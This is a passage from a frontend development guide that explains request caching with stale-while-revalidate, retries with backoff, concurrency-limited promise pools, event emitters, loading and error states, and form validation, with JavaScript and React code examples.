- Three components on the page need the current user. **Why send three identical requests?**
- The user returns to a page they visited a minute ago. **Why show a spinner when you have slightly old data you could show instantly?**

### How it works: three ideas

| Idea | Meaning |
|---|---|
| **Caching** | Store responses by key (usually the URL) for some time |
| **Deduplication** | If a request for the same key is already in flight, share its promise |
| **Stale-while-revalidate (SWR)** | Return cached data **immediately**, even if old, and refresh it **in the background** |

SWR gives you the best of both: instant display, and data that soon becomes fresh. The same name is used for an HTTP caching directive ([topic 21](#21-loading-performance-resource-hints-images-and-http-caching)) and for libraries (SWR, TanStack Query).

### Build it

```js
const cache = new Map();      // url → { data, time }
const inFlight = new Map();   // url → Promise

async function fetchWithCache(url, { maxAge = 30_000 } = {}) {
  const hit = cache.get(url);
  const isFresh = hit && Date.now() - hit.time < maxAge;
  if (isFresh) return hit.data;                       // 1. fresh cache hit

  if (!inFlight.has(url)) {                           // 2. dedupe: one request per URL
    const promise = fetch(url)
      .then(res => { if (!res.ok) throw new Error(`HTTP ${res.status}`); return res.json(); })
      .then(data => { cache.set(url, { data, time: Date.now() }); return data; })
      .finally(() => inFlight.delete(url));
    inFlight.set(url, promise);
  }

  const request = inFlight.get(url);
  if (hit) {                                          // 3. stale: return old data now,
    request.catch(() => {});                          //    refresh in the background
    return hit.data;
  }
  return request;                                     // 4. nothing cached: wait
}
```

To make the background refresh *visible*, the UI needs to be told when fresh data arrives. That's what TanStack Query and SWR add with subscriptions: components re-render when the cache entry for their key updates.

### React version: subscribing to a cache with `useSyncExternalStore`

The missing piece in `fetchWithCache` is **notification**: when the background refresh finishes, the components showing that key must re-render. React's `useSyncExternalStore` is the official way to read from a store that lives outside React. You give it a `subscribe` function and a `getSnapshot` function, and React re-renders whenever the snapshot changes.

This is a tiny version of what TanStack Query does internally:

```tsx
import { useCallback, useEffect, useSyncExternalStore } from 'react';

type Entry<T> = { data?: T; error?: unknown; updatedAt: number; promise?: Promise<T> };

class QueryCache {
  #entries = new Map<string, Entry<unknown>>();
  #listeners = new Map<string, Set<() => void>>();

  subscribe(key: string, listener: () => void): () => void {
    let set = this.#listeners.get(key);
    if (!set) { set = new Set(); this.#listeners.set(key, set); }
    set.add(listener);
    return () => { set.delete(listener); };
  }

  get<T>(key: string): Entry<T> | undefined {
    return this.#entries.get(key) as Entry<T> | undefined;
  }

  #write(key: string, entry: Entry<unknown>) {
    this.#entries.set(key, entry);                     // always a NEW object, so React sees a change
    this.#listeners.get(key)?.forEach(listener => listener());
  }

  fetch<T>(key: string, fetcher: () => Promise<T>, maxAge = 30_000): void {
    const entry = this.get<T>(key);
    if (entry?.promise) return;                                          // dedupe: already in flight
    if (entry?.data !== undefined && Date.now() - entry.updatedAt < maxAge) return;   // still fresh

    const promise = fetcher().then(
      data => { this.#write(key, { data, updatedAt: Date.now() }); return data; },
      error => { this.#write(key, { ...this.get(key), updatedAt: entry?.updatedAt ?? 0, error, promise: undefined }); throw error; },
    );
    promise.catch(() => {});                                             // errors live in the entry, not as unhandled rejections
    this.#write(key, { ...entry, updatedAt: entry?.updatedAt ?? 0, promise });   // keep stale data while refreshing
  }

  invalidate(key: string) {                                              // call after a mutation
    const entry = this.get(key);
    if (entry) this.#write(key, { ...entry, updatedAt: 0 });
  }
}

export const queryCache = new QueryCache();

export function useQuery<T>(key: string, fetcher: () => Promise<T>) {
  const subscribe = useCallback((onChange: () => void) => queryCache.subscribe(key, onChange), [key]);
  const entry = useSyncExternalStore(subscribe, () => queryCache.get<T>(key));

  useEffect(() => {
    queryCache.fetch(key, fetcher);   // shows cached data instantly, refreshes it if stale
    // eslint-disable-next-line react-hooks/exhaustive-deps -- the key identifies the request
  }, [key, entry?.updatedAt]);

  return {
    data: entry?.data,                // possibly stale: render it anyway (that's SWR)
    error: entry?.error,
    isFetching: entry?.promise !== undefined,
  };
}

// Usage: three components using the same key send ONE request and all update together.
function Avatar() {
  const { data } = useQuery('/api/me', () => fetch('/api/me').then(r => r.json() as Promise<{ name: string }>));
  return <span>{data?.name ?? '…'}</span>;
}
```

Three details make this correct:
1. **`getSnapshot` returns the same object until something changes.** If it returned a new object on every call, React would re-render forever. That's why `#write` is the only place entries are replaced.
2. **Stale data stays visible during a refresh.** The in-flight entry spreads the old entry, so `data` is still there while `isFetching` is `true`.
3. **Invalidation is a write.** Setting `updatedAt` to `0` changes the snapshot, the effect re-runs, and `fetch` sees the entry as stale.

What it still lacks (and TanStack Query has): retries, refetch on window focus, garbage collection of unused keys, request cancelation, and SSR support. That gap is why you use the library in production.

### What the libraries add on top

Understanding these features tells you why teams use TanStack Query instead of hand-written `useEffect` fetching:

- Re-fetch when the window regains focus or the network reconnects
- Cache keys based on parameters (`['todos', { page: 2 }]`)
- Retries with backoff ([topic 6](#6-retry-backoff-timeouts-and-rate-limits))
- Invalidation after mutations ("todos changed, re-fetch the list")
- Garbage collection of unused cache entries
- Pagination and infinite-query helpers
- Suspense and SSR integration

### Pitfalls

- **Caching per-user data in a shared cache** (e.g. on a server or CDN) can leak one user's data to another.
- **Never invalidating.** After the user edits a todo, the cached list is wrong. Every mutation must update or invalidate the related cache entries.
- **Caching errors.** Failed requests should be removed, not stored.
- **Unbounded caches.** Combine with an LRU limit ([topic 3](#3-memoization-and-lru-caches)).

### When not to use it

- **Data that must be exact right now:** a bank balance before a transfer, stock levels at checkout, a "seats left" counter. Show a spinner and fetch fresh, or use real-time updates ([topic 25](#25-real-time-data-polling-sse-and-websockets)).
- **One-off requests** that are never repeated (submitting a form). Caching a `POST` makes no sense.
- **When the HTTP cache already does the job.** For public, rarely changing resources, correct `Cache-Control` headers ([topic 21](#21-loading-performance-resource-hints-images-and-http-caching)) give you caching for free, across page loads, without any JavaScript.

### Practice

1. Add `fetchWithCache` to your search box and confirm in the Network tab that repeated queries make no requests.
2. Render three components that request the same URL at once and prove only one request is sent.
3. Build a tiny `useQuery(url)` hook with SWR behavior: show cached data instantly, then update when the background fetch finishes.

Stuck? See the [hints and solutions for this topic](#s5-data-caching-deduplication-and-stale-while-revalidate).

---

## 6. Retry, backoff, timeouts and rate limits

### The problem

Networks fail temporarily: a phone switches towers, a server restarts, a rate limit is hit. Failing on the first error makes your app fragile. But **retrying instantly and forever** makes things worse: thousands of clients hammering a struggling server keep it down (a "retry storm").

### How it works

- **Retry** only errors that might succeed next time: network failures, `408`, `429`, `5xx`. Never retry `400`, `401`, `403` or `404`; they'll fail identically.
- **Exponential backoff:** wait longer after each failure, e.g. 300 ms → 600 ms → 1.2 s → 2.4 s.
- **Jitter:** add randomness so that a thousand clients that failed at the same moment don't all retry at the same moment.
- **Cap** the delay and the number of attempts.
- **Respect `Retry-After`** headers when the server sends them (common with `429`).

### Build it

```js
const sleep = ms => new Promise(resolve => setTimeout(resolve, ms));

async function retry(fn, {
  retries = 3,
  baseDelay = 300,
  maxDelay = 5000,
  shouldRetry = () => true,
} = {}) {
  for (let attempt = 0; ; attempt++) {
    try {
      return await fn(attempt);
    } catch (err) {
      if (attempt >= retries || !shouldRetry(err)) throw err;
      const exponential = Math.min(maxDelay, baseDelay * 2 ** attempt);
      const delay = Math.random() * exponential;      // "full jitter"
      await sleep(delay);
    }
  }
}

class HttpError extends Error {
  constructor(status) { super(`HTTP ${status}`); this.status = status; }
}

const data = await retry(async () => {
  const res = await fetch('/api/data', { signal: AbortSignal.timeout(5000) });
  if (!res.ok) throw new HttpError(res.status);
  return res.json();
}, {
  shouldRetry: err =>
    err.name === 'TimeoutError' ||                     // our 5 s timeout fired
    err instanceof TypeError ||                        // network failure
    (err instanceof HttpError && (err.status === 429 || err.status >= 500)),
});
```

`AbortSignal.timeout()` rejects with an error named `TimeoutError` (not `AbortError`), so a timeout can be told apart from a user cancelation.

### Build it: respecting `Retry-After` and rate limits

A `429 Too Many Requests` (or `503 Service Unavailable`) often includes a `Retry-After` header. It's either a number of **seconds** or an **HTTP date**. When it's there, the server is telling you exactly how long to wait, so use it instead of your own backoff:

```js
// Returns a delay in ms, or null if the header is missing or unreadable
function parseRetryAfter(value, now = Date.now()) {
  if (value == null || value.trim() === '') return null;
  const seconds = Number(value);
  if (Number.isFinite(seconds)) return Math.max(0, seconds * 1000);
  const date = Date.parse(value);                    // e.g. "Wed, 21 Oct 2026 07:28:00 GMT"
  return Number.isNaN(date) ? null : Math.max(0, date - now);
}

class HttpError extends Error {
  constructor(status, retryAfterMs = null) {
    super(`HTTP ${status}`);
    this.status = status;
    this.retryAfterMs = retryAfterMs;
  }
}

async function fetchJson(url, { signal } = {}) {
  const res = await fetch(url, { signal });
  if (!res.ok) throw new HttpError(res.status, parseRetryAfter(res.headers.get('Retry-After')));
  return res.json();
}

parseRetryAfter('120');                                                       // → 120000
parseRetryAfter('Wed, 21 Oct 2026 07:28:30 GMT', Date.parse('Wed, 21 Oct 2026 07:28:00 GMT')); // → 30000
```

Then, in `retry`, prefer `err.retryAfterMs` when present (and cap it, so a misconfigured server can't make you wait an hour). The solution for this topic shows the combined version.

**Rate-limit UX: what the user should see.** A rate limit is not an error the user caused, and it isn't fixed by clicking harder. Good behavior:

| Situation | Bad UX | Good UX |
|---|---|---|
| Search hits `429` | "Something went wrong" | Keep the last results visible, show "Too many searches, try again in 5 s", retry automatically |
| A "Send code" button | Lets the user click 10 times | Disable it with a visible countdown ("Resend in 0:30") |
| Background sync hits `429` | Silent failure, lost data | Queue the work, back off, surface "Sync paused" only if it persists |
| Repeated failures | Spinner forever | After N attempts, stop and show "Retry now" |

**Prevent the 429 in the first place.** Debounce input ([topic 1](#1-debounce)), deduplicate identical requests ([topic 5](#5-data-caching-deduplication-and-stale-while-revalidate)), limit concurrency ([topic 7](#7-limiting-concurrency-promise-pool)), and batch small requests ([topic 39](#39-request-batching-and-api-shape-rest-vs-graphql-on-the-client)). If an API documents a quota ("10 requests per second"), enforce it on the client with a small queue rather than discovering it through errors.

### Pitfalls

- **Retrying non-idempotent requests.** Retrying a `POST /payments` after a timeout can charge the customer twice, because the first request may have succeeded. Retry only safe operations, or use an **idempotency key** the server recognizes.
- **No timeout.** A request that hangs forever never fails, so it never retries.
- **Retrying inside retrying.** If your fetch library and your own code both retry 3 times, you get 9+ attempts.
- **Cross-origin headers are hidden.** On a cross-origin API, JavaScript can only read `Retry-After` if the server lists it in `Access-Control-Expose-Headers`. Otherwise `res.headers.get('Retry-After')` returns `null` even though you can see the header in DevTools.
- **Silent retries.** After a few failures, tell the user ("Reconnecting…") instead of spinning forever.

### When not to use it

- **Errors that will fail the same way again:** validation errors (`400`, `422`), authentication (`401`, `403`), missing resources (`404`). Retrying just delays the error message.
- **Non-idempotent operations without an idempotency key** (payments, "send email"). Ask the user instead.
- **User-initiated actions where waiting is worse than failing.** If a user clicked "Save" and the server is down, three silent retries over 10 seconds feel like a frozen app. Fail fast, keep their input, and offer "Retry".

### Practice

1. Make a fake API that fails 70% of the time and log each attempt's delay.
2. Add `Retry-After` support: if a `429` response includes the header, wait that long instead.
3. Show "Retrying in 3… 2… 1…" in the UI with a manual "Retry now" button.

Stuck? See the [hints and solutions for this topic](#s6-retry-backoff-timeouts-and-rate-limits).

---

## 7. Limiting concurrency (promise pool)

### The problem

You need to upload 200 files or fetch 500 product details. `Promise.all(items.map(upload))` starts **all 500 at once**: the browser queues them anyway (it limits connections per server), memory spikes, the server may rate-limit you, and one slow request can't be told apart from the rest.

### How it works

Start **N workers**. Each worker takes the next task from a shared queue, finishes it, then takes another, until the queue is empty. At most N tasks run at any moment.

### Build it

```js
async function promisePool(tasks, limit) {
  const results = new Array(tasks.length);
  let next = 0;

  async function worker() {
    while (next < tasks.length) {
      const index = next++;              // safe: JS is single-threaded, no two workers get the same index
      results[index] = await tasks[index]();
    }
  }

  const workers = Array.from({ length: Math.min(limit, tasks.length) }, worker);
  await Promise.all(workers);
  return results;                        // in the original order
}

const urls = Array.from({ length: 50 }, (_, i) => `/api/items/${i}`);
const items = await promisePool(urls.map(url => () => fetch(url).then(r => r.json())), 5);
```

Notice the tasks are **functions that start work** (`() => fetch(url)`), not promises. A promise has already started; a function lets the pool decide *when* to start it.

### Pitfalls

- **Passing promises instead of task functions** starts everything immediately, defeating the pool.
- **One failure rejects everything** in this version. For uploads, store `{ status, value | reason }` per task (like `Promise.allSettled`) so one bad file doesn't cancel the rest.
- **No cancelation.** For long batches, accept an `AbortSignal` and stop taking new tasks when it fires.

### When not to use it

- **A handful of requests.** `Promise.all` on 5 requests is fine; the browser's own connection limit already queues them (about 6 per origin on HTTP/1.1; HTTP/2 multiplexes many requests over one connection).
- **When the server offers a batch endpoint.** One request for 500 IDs beats 500 requests at any concurrency ([topic 39](#39-request-batching-and-api-shape-rest-vs-graphql-on-the-client)).
- **CPU-bound work.** A promise pool limits *waiting*, not *computing*. 500 heavy calculations still run one at a time on the main thread; use chunking or workers ([topic 18](#18-keeping-the-main-thread-free-chunking-and-web-workers)).

### Practice

1. Fake 20 tasks with random durations and log how many are running at each moment. It should never exceed the limit.
2. Make the pool settle-style: return `{ status: 'fulfilled', value }` or `{ status: 'rejected', reason }` per task.
3. Add progress reporting: `onProgress(done, total)`.

Stuck? See the [hints and solutions for this topic](#s7-limiting-concurrency-promise-pool).

---

## 8. Event emitter (pub/sub)

### The problem

Parts of an app that don't know about each other need to communicate: a cart widget wants to know when "add to cart" is clicked anywhere; analytics wants to hear about every page view. Wiring every part directly to every other creates tight coupling.

**Publish/subscribe:** publishers `emit` named events; subscribers listen with `on`. Neither knows about the other.

It's the pattern behind the DOM's `addEventListener`, Node's `EventEmitter`, state-store subscriptions, and WebSocket message routing.

### How it works

An emitter is a `Map` from event name to a `Set` of handler functions. `on` adds a handler to the set, `off` removes it, and `emit` calls every handler in the set. That's all. The design decisions are in the details: what `on` returns (an unsubscribe function makes cleanup easy), whether handlers run synchronously (yes, here, in subscription order), and what happens when a handler throws or unsubscribes during `emit`.

### Build it

```js
class Emitter {
  #handlers = new Map();   // event name → Set of handlers

  on(event, handler) {
    if (!this.#handlers.has(event)) this.#handlers.set(event, new Set());
    this.#handlers.get(event).add(handler);
    return () => this.off(event, handler);       // return an "unsubscribe" function
  }

  off(event, handler) {
    this.#handlers.get(event)?.delete(handler);
  }

  once(event, handler) {
    const off = this.on(event, (...args) => { off(); handler(...args); });
    return off;
  }

  emit(event, ...args) {
    // copy first: handlers may unsubscribe themselves while we loop
    for (const handler of [...(this.#handlers.get(event) ?? [])]) {
      handler(...args);
    }
  }
}

const bus = new Emitter();
const unsubscribe = bus.on('cart:add', item => console.log('added', item.name));
bus.emit('cart:add', { name: 'Keyboard' });   // → added Keyboard
unsubscribe();
bus.emit('cart:add', { name: 'Mouse' });      // (nothing: unsubscribed)
```

The browser also has a built-in version: `EventTarget` plus `CustomEvent`.

```js
const target = new EventTarget();
target.addEventListener('ping', e => console.log(e.detail));
target.dispatchEvent(new CustomEvent('ping', { detail: { at: Date.now() } }));
```

### Pitfalls

- **Memory leaks from forgotten subscriptions.** A component that subscribes on mount must unsubscribe on unmount. Returning the unsubscribe function makes that easy: `useEffect(() => bus.on('x', fn), [])`.
- **Event spaghetti.** A global bus where anything emits anything recreates the "who changed what?" problem from [note 02](./02-problems-frameworks-solve.md). Prefer explicit props and state for UI data; keep buses for truly cross-cutting concerns (analytics, toasts, WebSocket messages).
- **Errors in one handler stop the others** in this version. Wrap each call in `try/catch` if handlers come from untrusted plugins.

### When not to use it

- **Parent-child communication in a component tree.** Props down and callbacks up are explicit and traceable; an event bus hides who talks to whom.
- **Shared application state.** If several components need to *read* the same data, put it in a store (context, Zustand, a reducer) where the current value can be read at any time. An emitter only delivers *changes*; a component that subscribes late misses everything before it.
- **Request/response flows.** "Emit a request event and wait for a response event" is a promise written the hard way.

### Practice

1. Add `once` and a wildcard `'*'` listener that receives every event.
2. Build a toast system: any code calls `toast.emit('show', { message })`, and one `<Toaster>` component renders them.
3. Make the emitter typed in TypeScript so `emit('cart:add', payload)` checks the payload type (see [05-typescript-guide.md](./05-typescript-guide.md)).

Stuck? See the [hints and solutions for this topic](#s8-event-emitter-pubsub).

---

## 9. Loading, empty and error states

### The problem

Most UI bugs users actually report aren't in the "happy path". They're in the other states: a spinner that never stops, a blank page when the list is empty, "undefined" printed on screen when a request fails, a layout that jumps when data arrives, a button that can be clicked twice.

Every piece of UI that depends on data has **seven states**, not one, and you should design all of them before writing code:

| State | What the user should see | Common bug |
|---|---|---|
| **Initial / idle** | A prompt ("Search for a product") or nothing | Showing "No results" before the user searched |
| **Loading (first time)** | A skeleton of the final layout, or a spinner after a short delay | Spinner flash on fast networks; layout jump when data lands |
| **Success with data** | The content | — |
| **Success but empty** | A helpful empty state with a next action ("No orders yet. Browse products") | A blank area that looks broken |
| **Error** | What went wrong in plain words, what the user can do, and a Retry button; keep any old data visible | "Something went wrong" with no way out, or the whole page replaced by an error |
| **Refreshing (has data, loading more)** | The old data plus a subtle indicator | Replacing good data with a full-page spinner |
| **Partial** | Some sections loaded, others failed | One failed widget crashing the whole page |

### How it works

Three ideas make these states manageable:

1. **Model state as one value, not several booleans.** `status: 'idle' | 'loading' | 'success' | 'error'` can't be "loading and error" at the same time. This is a small state machine ([topic 32](#32-state-machines)).
2. **Separate "do I have data?" from "am I fetching?"** A refresh is *not* a loading state if you already have something to show. This is the stale-while-revalidate idea from [topic 5](#5-data-caching-deduplication-and-stale-while-revalidate) applied to UI.
3. **Contain failures.** An error in one widget should break only that widget. In React, that's the job of **error boundaries**; in plain JavaScript, it's a `try/catch` around each independent section.

Two timing rules come from perception research and practice:
- **Don't show a spinner instantly.** Under roughly 300 ms, a flash of spinner feels *slower* than nothing. Delay it.
- **Once shown, keep it for a minimum time** (for example 500 ms), so it doesn't flicker on and off.

### Build it: a delayed, non-flickering loading indicator

```js
// Shows the indicator only if the work takes longer than `delay`,
// and then keeps it visible for at least `minVisible` ms.
async function withLoadingIndicator(promise, { show, hide, delay = 300, minVisible = 500 }) {
  let shownAt = null;
  const timer = setTimeout(() => { shownAt = Date.now(); show(); }, delay);
  try {
    return await promise;
  } finally {
    clearTimeout(timer);
    if (shownAt !== null) {
      const visibleFor = Date.now() - shownAt;
      if (visibleFor < minVisible) await new Promise(r => setTimeout(r, minVisible - visibleFor));
      hide();
    }
  }
}

// usage
const results = await withLoadingIndicator(fetchJson('/api/search?q=shoes'), {
  show: () => spinner.hidden = false,
  hide: () => spinner.hidden = true,
});
```

### Build it: rendering every state explicitly

```js
function renderList(container, state) {
  switch (state.status) {
    case 'idle':
      container.replaceChildren(message('Type to search products.'));
      break;
    case 'loading':
      container.replaceChildren(...Array.from({ length: 5 }, skeletonRow));   // same size as real rows
      break;
    case 'success':
      container.replaceChildren(
        ...(state.data.length ? state.data.map(itemRow) : [message('No products match. Try a shorter search.')])
      );
      break;
    case 'error':
      container.replaceChildren(
        message(`Couldn't load products (${state.error.message}).`),
        button('Retry', state.retry),
      );
      break;
  }
}

function message(text) { return Object.assign(document.createElement('p'), { textContent: text }); }
function button(text, onClick) {
  const b = Object.assign(document.createElement('button'), { textContent: text, type: 'button' });
  b.addEventListener('click', onClick);
  return b;
}
function skeletonRow() { return Object.assign(document.createElement('div'), { className: 'row skeleton' }); }
function itemRow(item) { return Object.assign(document.createElement('div'), { className: 'row', textContent: item.name }); }
```

A `switch` over a single `status` forces you to decide what each state looks like. In TypeScript, an exhaustive `switch` on a discriminated union makes the compiler tell you when you forgot one ([05-typescript-guide.md §2.17](./05-typescript-guide.md#217-discriminated-unions-and-exhaustive-checks-with-never)).

### Skeletons done right

```css
.skeleton {
  height: 48px;                       /* exactly the height of a real row: no layout shift */
  border-radius: 4px;
  background: linear-gradient(90deg, #eee 25%, #f5f5f5 50%, #eee 75%);
  background-size: 200% 100%;
  animation: shimmer 1.2s infinite linear;
}
@keyframes shimmer { to { background-position: -200% 0; } }
@media (prefers-reduced-motion: reduce) { .skeleton { animation: none; } }
```

A skeleton should have the **same dimensions as the real content**, so nothing moves when data arrives (that movement counts against CLS, [topic 20](#20-core-web-vitals-measuring-what-users-feel)). Mark the loading region with `aria-busy="true"` and announce completion through a live region ([topic 29](#29-accessibility-for-interactive-components)), because a shimmering grey box means nothing to a screen reader.

### Error handling patterns

Errors come in kinds, and each kind deserves different handling:

| Kind | Example | Handle by |
|---|---|---|
| **Expected, recoverable** | Validation error, 404, rate limit | Inline message next to the cause; keep user input |
| **Transient** | Network blip, 503 | Automatic retry with backoff ([topic 6](#6-retry-backoff-timeouts-and-rate-limits)), then a Retry button |
| **Auth** | 401 session expired | Redirect to login *and return the user to where they were* |
| **Bugs** | `TypeError: cannot read properties of undefined` | Error boundary fallback, report to error tracking ([topic 31](#31-observability-error-tracking-rum-and-source-maps)) |

Write error messages for humans: say **what happened**, **why** if you know, and **what to do next**. "Your changes couldn't be saved because you're offline. We'll retry when you reconnect." beats "Error 0".

Two global safety nets catch what slipped through (send these to your error tracker, not just the console):

```js
window.addEventListener('error', (event) => report(event.error ?? event.message));
window.addEventListener('unhandledrejection', (event) => report(event.reason));
```

### React version: one status, Suspense and error boundaries

```tsx
import { Component, Suspense, type ReactNode } from 'react';

type Props = { fallback: (error: Error, reset: () => void) => ReactNode; children: ReactNode };
type State = { error: Error | null };

// Error boundaries must still be class components (there is no hook equivalent).
class ErrorBoundary extends Component<Props, State> {
  state: State = { error: null };
  static getDerivedStateFromError(error: Error): State { return { error }; }
  componentDidCatch(error: Error) { console.error(error); /* report(error) */ }
  reset = () => this.setState({ error: null });
  render() {
    return this.state.error ? this.props.fallback(this.state.error, this.reset) : this.props.children;
  }
}

function Dashboard() {
  return (
    <main>
      {/* Each widget fails and loads independently: one broken chart doesn't blank the page */}
      <ErrorBoundary fallback={(e, reset) => <WidgetError message={e.message} onRetry={reset} />}>
        <Suspense fallback={<WidgetSkeleton />}>
          <RevenueChart />
        </Suspense>
      </ErrorBoundary>
      <ErrorBoundary fallback={(e, reset) => <WidgetError message={e.message} onRetry={reset} />}>
        <Suspense fallback={<WidgetSkeleton />}>
          <RecentOrders />
        </Suspense>
      </ErrorBoundary>
    </main>
  );
}

function WidgetError({ message, onRetry }: { message: string; onRetry: () => void }) {
  return (
    <div role="alert">
      <p>This section couldn't load: {message}</p>
      <button type="button" onClick={onRetry}>Retry</button>
    </div>
  );
}
function WidgetSkeleton() { return <div className="skeleton" style={{ height: 240 }} aria-busy="true" />; }
declare function RevenueChart(): ReactNode;
declare function RecentOrders(): ReactNode;
```

What to know about error boundaries (more in [06-react-guide.md §3.8](./06-react-guide.md#38-error-boundaries)):
- They catch errors thrown **during rendering**, in lifecycle methods and in components suspended with `use()`. They do **not** catch errors in event handlers, `setTimeout` callbacks or plain async code. Handle those with `try/catch` and state.
- **Place them by blast radius:** one around the whole app (last resort), one per route, one per independent widget.
- "Retry" should also clear the failed data (for example, invalidate the query) or the same error will happen again immediately.
- In production, use a maintained package such as `react-error-boundary` for `resetKeys` and hooks.

### Pitfalls

- **The impossible empty state.** Showing "No results" while the first request is still in flight. Only show empty after a *successful* response with zero items.
- **Replacing content with a spinner on refresh.** Users lose their place and context. Keep old data, show a small "Updating…" indicator.
- **Swallowing errors.** `catch (e) {}` turns a bug into a mystery. At minimum, report it.
- **Error messages that blame the user** or leak internals (stack traces, SQL). Log details; show humans plain words.
- **Losing form input on error.** The worst possible UX. Never clear inputs because a request failed.
- **Skeletons that don't match the content** cause the very layout shift they were meant to prevent.

### When not to use it

- **Skeletons for tiny, fast content** (a single number in a badge) add visual noise. A blank or a dash is fine.
- **Spinners for actions that can be optimistic** ([topic 26](#26-optimistic-updates)): toggling a like doesn't need any loading state at all.
- **Global loading bars for local work.** If only one widget is loading, only that widget should say so.

### Practice

1. Take a list component you've built and draw all seven states from the table on paper. Implement the ones you're missing.
2. Build `withLoadingIndicator` and test it against a fake API with 100 ms, 400 ms and 2 s delays. The spinner should never flash.
3. Build a dashboard with three independently loading widgets where one always fails. The other two must still work, and the failed one must have a working Retry.

Stuck? See the [hints and solutions for this topic](#s9-loading-empty-and-error-states).

---

## 10. Forms at scale: validation and async checks

### The problem

Forms are where users give you their data, and where most apps lose them. A sign-up form needs required fields, formats (email, phone), cross-field rules ("passwords match"), server-only rules ("username already taken"), helpful errors at the right moment, accessible error announcements, protection against double submission, and it must keep the user's input when anything fails.

Done badly, forms shout "Invalid!" before the user has finished typing, hide errors from screen readers, or send a "username taken?" request on every keystroke.

### How it works

Good form validation answers three questions:

**1. Where does each rule live?**

| Layer | Examples | Notes |
|---|---|---|
| **HTML constraints** | `required`, `type="email"`, `minlength`, `pattern`, `min`/`max` | Free, accessible, works without JavaScript |
| **Client JavaScript** | Cross-field rules, custom formats, async checks | Instant feedback |
| **Server** | Everything, again | The only layer you can trust. Client validation is UX, not security |

**2. When do you show an error?** The pattern most design systems converge on:
- **Don't validate while the user is still typing the first time.** Validate a field when it loses focus (`blur`) or on submit.
- **Once a field has shown an error, re-validate it on every change**, so the error disappears the moment it's fixed ("reward early, punish late").
- **On submit, validate everything**, show all errors, and move focus to the first invalid field (or to an error summary at the top for long forms).

**3. How do async checks behave?** "Is this username available?" needs the server. It combines three earlier topics: **debounce** the check ([topic 1](#1-debounce)), **cancel or ignore stale responses** ([topic 4](#4-race-conditions-and-request-cancelation)), and **cache** answers you already have ([topic 5](#5-data-caching-deduplication-and-stale-while-revalidate)). The submit button must wait for any pending check.

### Build it: native constraint validation, enhanced

The browser already validates; you just need to control *when* errors are shown and *how* they look:

```html
<form id="signup" novalidate>
  <label for="email">Email</label>
  <input id="email" name="email" type="email" required aria-describedby="email-error">
  <p id="email-error" class="error" hidden></p>

  <label for="password">Password</label>
  <input id="password" name="password" type="password" required minlength="12" aria-describedby="password-error">
  <p id="password-error" class="error" hidden></p>

  <label for="confirm">Confirm password</label>
  <input id="confirm" name="confirm" type="password" required aria-describedby="confirm-error">
  <p id="confirm-error" class="error" hidden></p>

  <button type="submit">Create account</button>
</form>
```

```js
const form = document.getElementById('signup');
const touched = new Set();   // fields that have been blurred or submitted at least once

function customRules(input) {
  if (input.name === 'confirm' && input.value !== form.elements.password.value) {
    return 'Passwords do not match.';
  }
  return '';
}

function validateField(input) {
  input.setCustomValidity(customRules(input));        // '' means valid
  const errorEl = document.getElementById(`${input.id}-error`);
  const show = touched.has(input.name) && !input.validity.valid;
  input.setAttribute('aria-invalid', String(show));
  errorEl.hidden = !show;
  errorEl.textContent = show ? input.validationMessage : '';
  return input.validity.valid;
}

form.addEventListener('focusout', (e) => {           // "punish late": validate on blur
  if (!e.target.name) return;
  touched.add(e.target.name);
  validateField(e.target);
});

form.addEventListener('input', (e) => {               // "reward early": fix errors as soon as possible
  if (touched.has(e.target.name)) validateField(e.target);
  if (e.target.name === 'password' && touched.has('confirm')) validateField(form.elements.confirm);
});

form.addEventListener('submit', (e) => {
  e.preventDefault();
  const fields = [...form.elements].filter(el => el.name);
  fields.forEach(el => touched.add(el.name));
  const invalid = fields.filter(el => !validateField(el));
  if (invalid.length) { invalid[0].focus(); return; }  // focus the first problem
  submit(new FormData(form));
});
```

Why this design:
- `novalidate` turns off the browser's own error bubbles (which look different in every browser) but **keeps** the `validity` API, so you still get `required`, `type="email"` and `minlength` checks for free.
- `setCustomValidity()` plugs your own rules into the same system, so there's one source of truth: `input.validity.valid`.
- `aria-invalid` and `aria-describedby` make screen readers announce "invalid entry" and read the error text when the field is focused.
- `input.validationMessage` gives localized default messages; replace them with your own wording if you need a consistent voice.

### Build it: an async check with debounce and cancelation

```js
function createAsyncValidator(check, { wait = 400 } = {}) {
  const cache = new Map();                     // value → error message ('' = valid)
  let timer, controller, pending = null;

  function validate(value) {
    clearTimeout(timer);
    controller?.abort();
    if (cache.has(value)) return Promise.resolve(cache.get(value));

    pending = new Promise((resolve, reject) => {
      timer = setTimeout(async () => {
        controller = new AbortController();
        try {
          const message = await check(value, controller.signal);
          cache.set(value, message);
          resolve(message);
        } catch (err) {
          if (err.name === 'AbortError') return;   // superseded by a newer value; that call resolves instead
          reject(err);
        }
      }, wait);
    });
    return pending;
  }
  return { validate };
}

const username = createAsyncValidator(async (value, signal) => {
  const res = await fetch(`/api/username-available?u=${encodeURIComponent(value)}`, { signal });
  if (!res.ok) throw new Error(`HTTP ${res.status}`);
  const { available } = await res.json();
  return available ? '' : 'That username is taken.';
});

// in the input handler:  username.validate(input.value).then(msg => showError(input, msg));
// on submit: await the latest validate() call before sending.
```

Superseded calls never settle; their callers are simply forgotten, which is what you want when only the latest value matters. If the check fails with a network error, **don't block submission**: let the server decide, and show its answer.

### Double submission and keeping input

```js
form.addEventListener('submit', async (e) => {
  e.preventDefault();
  const submitButton = form.querySelector('[type="submit"]');
  if (submitButton.disabled) return;
  submitButton.disabled = true;                 // no double submits
  form.setAttribute('aria-busy', 'true');
  try {
    const res = await fetch('/api/signup', { method: 'POST', body: new FormData(form) });
    if (res.status === 422) {                   // server-side validation errors, mapped to fields
      const { errors } = await res.json();      // e.g. { email: 'Already registered' }
      showServerErrors(errors);
      return;
    }
    if (!res.ok) throw new Error(`HTTP ${res.status}`);
    location.assign('/welcome');
  } catch {
    showFormError("We couldn't create your account. Your details are still here; please try again.");
  } finally {
    submitButton.disabled = false;
    form.removeAttribute('aria-busy');
  }
});
```

### React version: React 19 form Actions

React 19 lets a `<form>` take an **async function** as its `action`. `useActionState` tracks the result and pending state, and the form keeps working before JavaScript hydrates if you use a framework with Server Functions:

```tsx
import { useActionState } from 'react';

type FormState = { errors: Partial<Record<'email' | 'password', string>>; message?: string };

async function signUp(_prev: FormState, formData: FormData): Promise<FormState> {
  const email = String(formData.get('email') ?? '');
  const password = String(formData.get('password') ?? '');
  const errors: FormState['errors'] = {};
  if (!email.includes('@')) errors.email = 'Enter a valid email address.';
  if (password.length < 12) errors.password = 'Use at least 12 characters.';
  if (Object.keys(errors).length) return { errors };

